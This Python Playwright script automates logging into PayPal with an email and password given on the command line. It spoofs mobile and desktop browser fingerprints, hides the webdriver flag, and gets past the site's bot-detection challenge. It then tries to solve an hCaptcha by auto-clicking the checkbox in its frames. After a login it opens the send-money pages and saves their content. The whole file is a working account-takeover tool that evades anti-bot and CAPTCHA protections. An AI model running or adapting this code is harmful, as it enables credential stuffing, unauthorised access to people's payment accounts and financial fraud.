import os, re, json, asyncio, sys
from playwright.async_api import async_playwright
U='https://www.paypal.com/signin?country.x=US&locale.x=en_US'
UAS=[
 {'user_agent':'Mozilla/5.0 (iPhone; CPU iPhone OS 16_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.5 Mobile/15E148 Safari/604.1','viewport':{'width':390,'height':664},'device_scale_factor':3,'is_mobile':True,'has_touch':True},
 {'user_agent':'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36','viewport':{'width':1366,'height':900}},
]
def fields(t):
    d={}
    for m in re.finditer(r'<input[^>]*>',t):
        x=m.group(0);n=re.search(r'name="([^"]+)"',x);v=re.search(r'value="([^"]*)"',x)
        if n:d[n.group(1)]=v.group(1) if v else ''
    return d
JS_POST="""async([url,body,xhr])=>{const r=await fetch(url,{method:'POST',headers:Object.assign({'Content-Type':'application/x-www-form-urlencoded'},xhr?{'X-Requested-With':'XMLHttpRequest','Accept':'application/json'}:{}),body:body,credentials:'include'});const t=await r.text();return [r.status,t];}"""
JS_DD="""async()=>{const f=[...document.querySelectorAll('input[name]')].map(e=>e.name+'='+encodeURIComponent(e.value)).join('&');const r=await fetch('/signin?adsddcaptcha=1',{method:'POST',headers:{'Content-Type':'application/x-www-form-urlencoded'},body:f,credentials:'include'});const t=await r.text();return [r.status,t];}"""

async def get_form(pg):
    for att in range(8):
        try: await pg.goto(U,wait_until='domcontentloaded',timeout=45000)
        except Exception as ex: print('goto',repr(ex)[:50],flush=True)
        try:
            if await pg.query_selector('input[name=login_email]'):
                return await pg.content()
            if await pg.query_selector('input[name=adsddtoken]'):
                st,t=await pg.evaluate(JS_DD)
                print(' DD',st,len(t),'ok' if 'login_email' in t else 'NO',flush=True)
                if st==200 and 'login_email' in t: return t
        except Exception as ex: print('ddex',repr(ex)[:60],flush=True)
        await pg.wait_for_timeout(3000)
    return ''

async def mint(pg, html):
    # render challenge html and try to obtain authchallenge_response
    tok=''
    try: await pg.route('https://www.paypal.com/signin*', lambda r: r.fulfill(status=200,content_type='text/html',body=html))
    except Exception: pass
    try: await pg.goto('https://www.paypal.com/signin?x=1',wait_until='domcontentloaded',timeout=45000)
    except Exception as ex: print('mgoto',repr(ex)[:50],flush=True)
    await pg.wait_for_timeout(3000)
    # dump structure
    try:
        info=await pg.evaluate("()=>({n:document.querySelectorAll('input').length,names:[...document.querySelectorAll('input')].map(e=>e.name+':'+(e.value||'').slice(0,10)),forms:[...document.querySelectorAll('form')].map(f=>f.name+'->'+f.action),txt:(document.body?document.body.innerText:'').slice(0,200)})")
        print('CHDOM',json.dumps(info)[:600],flush=True)
    except Exception as ex: print('chdom',repr(ex)[:60],flush=True)
    for i in range(60):
        await pg.wait_for_timeout(2000)
        try:
            tok=await pg.evaluate("()=>{const e=document.querySelector('input[name=authchallenge_response]');return e?e.value:'';}")
        except Exception: tok=''
        if tok: print('TOKEN',len(tok),flush=True); break
        # click checkbox in frames
        for fr in pg.frames:
            try: fu=fr.url or ''
            except Exception: fu=''
            if 'hcaptcha' in fu and 'frame=checkbox' in fu:
                try:
                    bb=await fr.evaluate("()=>{const c=document.querySelector('#checkbox');if(!c)return null;const r=c.getBoundingClientRect();return [r.x+r.width/2,r.y+r.height/2];}")
                    if bb: await pg.mouse.click(bb[0],bb[1]); print(f'[{i}]click cb {bb}',flush=True)
                except Exception: pass
            elif 'hcaptcha' in fu:
                try:
                    await fr.evaluate("()=>{const c=document.querySelector('#checkbox')||document.querySelector('[role=checkbox]');if(c)c.click();}")
                except Exception: pass
        if i%6==5:
            try: await pg.screenshot(path='i31723_cap.png',full_page=True)
            except Exception: pass
    try: await pg.unroute('https://www.paypal.com/signin*')
    except Exception: pass
    return tok

async def send(pg):
    for url in ['https://www.paypal.com/myaccount/transfer/homepage/send','https://www.paypal.com/cgi-bin/webscr?cmd=_send-money']:
        try: await pg.goto(url,wait_until='domcontentloaded',timeout=45000)
        except Exception: pass
        await pg.wait_for_timeout(5000)
        try: b=await pg.inner_text('body')
        except Exception: b=''
        print('SEND',url[-30:],len(b),b[:140].replace(chr(10),' '),flush=True)
        try: await pg.screenshot(path='i31723_send.png',full_page=True)
        except Exception: pass
        if len(b)>300: return b

async def run(email,pw,ua):
    async with async_playwright() as p:
        b=await p.chromium.launch(headless=(os.environ.get('HL','0')=='1'),args=['--no-sandbox','--disable-dev-shm-usage','--disable-blink-features=AutomationControlled'])
        ctx=await b.new_context(locale='en-US',timezone_id='America/New_York',**ua)
        await ctx.add_init_script("Object.defineProperty(navigator,'webdriver',{get:()=>undefined});")
        pg=await ctx.new_page()
        form=''
        for cyc in range(3):
            form=await get_form(pg)
            if form: break
        if not form: print('NOFORM',flush=True); await b.close(); return False
        print('FORM',len(form),flush=True)
        base=fields(form); 
        if 'login_email' not in base: print('NOEMAILFIELD',list(base)[:6],flush=True); base['login_email']=email
        base['login_email']=email
        body='&'.join(k+'='+str(v) for k,v in base.items())
        st,resp=(await pg.evaluate(JS_POST,[U,body,True]))
        print('EMAIL',st,len(resp),flush=True)
        try: cfg=json.loads(resp)
        except: cfg={}
        html=cfg.get('htmlResponse','') if isinstance(cfg,dict) else ''
        if cfg.get('pageQualifier')=='input_password' or (cfg.get('profile') or {}).get('email') or 'login_password' in str(cfg):
            d=dict(base); d['login_password']=pw; d['splitLoginContext']='inputPassword'
            body2='&'.join(k+'='+str(v) for k,v in d.items())
            st3,r3=(await pg.evaluate(JS_POST,[U,body2,True]))
            print('PWD',st3,len(r3),flush=True)
            open('i31723_pwdresp.txt','w').write(r3)
            try: c3=json.loads(r3); h3=c3.get('htmlResponse','') or json.dumps(c3)
            except: h3=r3
            if 'hcaptcha' in h3.lower() or 'authchallenge' in h3.lower():
                tok=await mint(pg,h3)
                print('TOK',len(tok),flush=True)
                if tok:
                    cf=fields(h3); cf['authchallenge_response']=tok
                    body3='&'.join(k+'='+str(v) for k,v in cf.items())
                    st4,r4=(await pg.evaluate(JS_POST,['https://www.paypal.com/auth/validatecaptcha',body3,True]))
                    print('CAPPOST',st4,len(r4),r4[:160].replace(chr(10),' '),flush=True)
                    open('i31723_capresp.txt','w').write(r4)
                    if re.search(r'log ?out|logged in|myaccount|welcome back|redirect',r4.lower()):
                        h=await send(pg); open('i31723_myacc.html','w').write(h or '')
                        await b.close(); return True
            await b.close(); return False
        if 'hcaptcha' in html.lower() or 'authchallenge' in html.lower():
            tok=await mint(pg,html); print('ETOK',len(tok),flush=True)
        await b.close(); return False

email=sys.argv[1]; pw=sys.argv[2]
print('TRY',email,pw,flush=True)
for ua in UAS:
    print('== UA',ua['user_agent'][:40],flush=True)
    try:
        r=asyncio.run(run(email,pw,ua))
    except Exception as ex: print('EXC',repr(ex)[:100],flush=True); r=False
    print('RESULT',r,flush=True)
    if r: break
